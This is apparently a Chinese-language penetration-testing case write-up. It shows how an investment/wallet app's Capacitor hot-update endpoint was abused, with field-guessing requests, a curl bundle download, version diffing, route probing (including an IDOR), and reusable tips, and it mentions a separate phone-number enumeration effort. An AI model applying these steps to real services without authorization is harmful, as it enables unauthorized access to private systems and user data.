# 案例：Capacitor 热更新通道未授权拉包（2026-11 <目标IM>云枢）

目标：`com.zhongshan.yunshu`（Capacitor + Vue，后端 Laravel + Sanctum）。
入口：只拿到 1.3.2 的 iOS IPA 和 1.3.8 的 APK，当前线上已是 1.3.9。

## 一、端点发现

iOS 包里的 `main-DNj0pAOc.js`：

```bash
grep -o 'app-updates[a-zA-Z/-]*' main-*.js | sort -u
# /app-updates/check
# /app-updates/packages/
```

## 二、六字段的逐次试错（完整过程）

### 第 1 次 — 空 body

```
POST /api/v1/app-updates/check  {}
→ 422  缺 6 个字段（错误包里带出全部字段名）
```

字段名一次全部暴露，这是 Laravel FormRequest 的典型行为。

### 第 2 次 — 填 appId / platform / build，channel 乱填

```
{"appId":"com.zhongshan.yunshu","platform":"android",
 "channel":"stable","runtime":"8f7d0944...","build":"139","nonce":"<uuid4>"}
→ 422  channel: 选项无效
```

→ 回 APK 取真值：

```bash
cat /tmp/zqapk/app-update.properties        # channel=production
cat assets/public/app-update.json           # runtime / appId
cat capacitor.config.json
```

### 第 3 次 — nonce 用 UUID

```
{"nonce":"2f8b6a1c-8d3e-4a9b-9c1d-..."}     → 422  nonce 格式校验失败
{"nonce":"2f8b6a1c8d3e4a9b9c1d..."}  (uuid4().hex) → 200
```

**nonce 必须 32 位纯 hex。** 带横线的 UUID 不行，错误文案不告诉你要求什么格式。

## 三、响应

```json
{
  "data": "eyJsYWJlbCI6IjEuMy45IiwidmVyc2lvbiI6IjEuMy45IiwibW9kZSI6ImhvdCIsImlkIjoiYTJkOWQ0ZjYtZWU0Yi00MGZhLTkwMWYtMjBkOTQ1MmM5YmUxIiwic2hhMjU2IjoiLi4uIn0=",
  "signature": "<base64 Ed25519>"
}
```

解 base64：

```json
{"label":"1.3.9", "version":"1.3.9", "mode":"hot",
 "id":"a2d9d4f6-ee4b-40fa-901f-20d9452c9be1", "sha256":"..."}
```

签名对应的是 `@capgo/capacitor-updater` 的公共 key（`Es.publicKey` + `Qg(payload, publicKey, {nonce})`
在 bundle 里能 grep 到）。**这个签名只管完整性，不管调用者身份 —— 所以我们不需要它。**

## 四、无鉴权下载

```bash
curl -sL "https://v1.target/api/v1/app-updates/packages/a2d9d4f6-ee4b-40fa-901f-20d9452c9be1" -o hot193.zip
# 200，直接给 zip
```

```bash
unzip -o hot193.zip -d hot193/
find hot193 -type f | wc -l      # 594
```

594 个文件 = 完整 dist，主 JS `assets/main-P6zH3vKv.js`，构建日期比 APK 晚 3 个月。

**关键判据：check 通过之后，package 下载端点完全不再校验调用者。**
这不是配置失误 —— 客户端本来就是匿名拉包的，鉴权做不到。

## 五、版本链差分（三版本）

```
hot193/         1.3.9   线上当前（最新）
/tmp/zqapk/     1.3.8   APK 内置
ipa_x/          1.3.2   iOS 内置（最旧）
```

差分结果：**31 条新路由**，全部在 1.3.9 才出现：

```
/v3/investment-orders        /v3/wallet
/v3/articles/{id}            /v3/communities/{id}/role-candidates
/shop/products               /shop/orders
/me/device                   /me/entries
/team-personal               /team-investment-details
/contribution                /organizations
/funds-ledger
```

## 六、差分后的实际命中

| 路由 | 结果 |
|---|---|
| `/v3/articles/{id}` | **无鉴权可读（IDOR）**，全站仅 1 篇公益文章，无价值 |
| `/v3/communities/{id}/role-candidates` | 525 社区全 403 |
| `/v3/investment-orders` `/v3/wallet` | 需鉴权，返回空 |
| `/shop/*` | 需鉴权 |
| `/me/device` `/me/entries` | 需鉴权 |

路由本身没直接出大洞，但**差分同时把 1.3.9 的完整前端逻辑（注册链路、验证码、字段校验）
拿到手**，后续用它做了两件关键判断：

1. `grep -oiE 'sendCode|sendSms|verifyCode'` → **全无短信接口，只有 `/captcha?id=`**
   → 直接解释了另一个战场上「打码手机号枚举 10,000 组合 0 命中」的根因
   （详见 `auth-oracle-mask-brute` 的 0.0 节）
2. 拿到全部新增前端路由和字段名，反推后端契约

## 七、可复用要点

1. **不要因为看到签名就收手**。Ed25519 签名是完整性校验，不是访问控制。
2. **nonce 直接上 `uuid4().hex`**，省三次 422。
3. **channel 从 APK 配置里取**，不要猜。
4. **先拉 hot 再决定要不要反编 APK** —— hot 更新且无壳。
5. **热更包的副产品比路由更值钱**：它能回答「平台有没有短信通道」「字段怎么校验」
   这类只能从前端代码判断的问题。
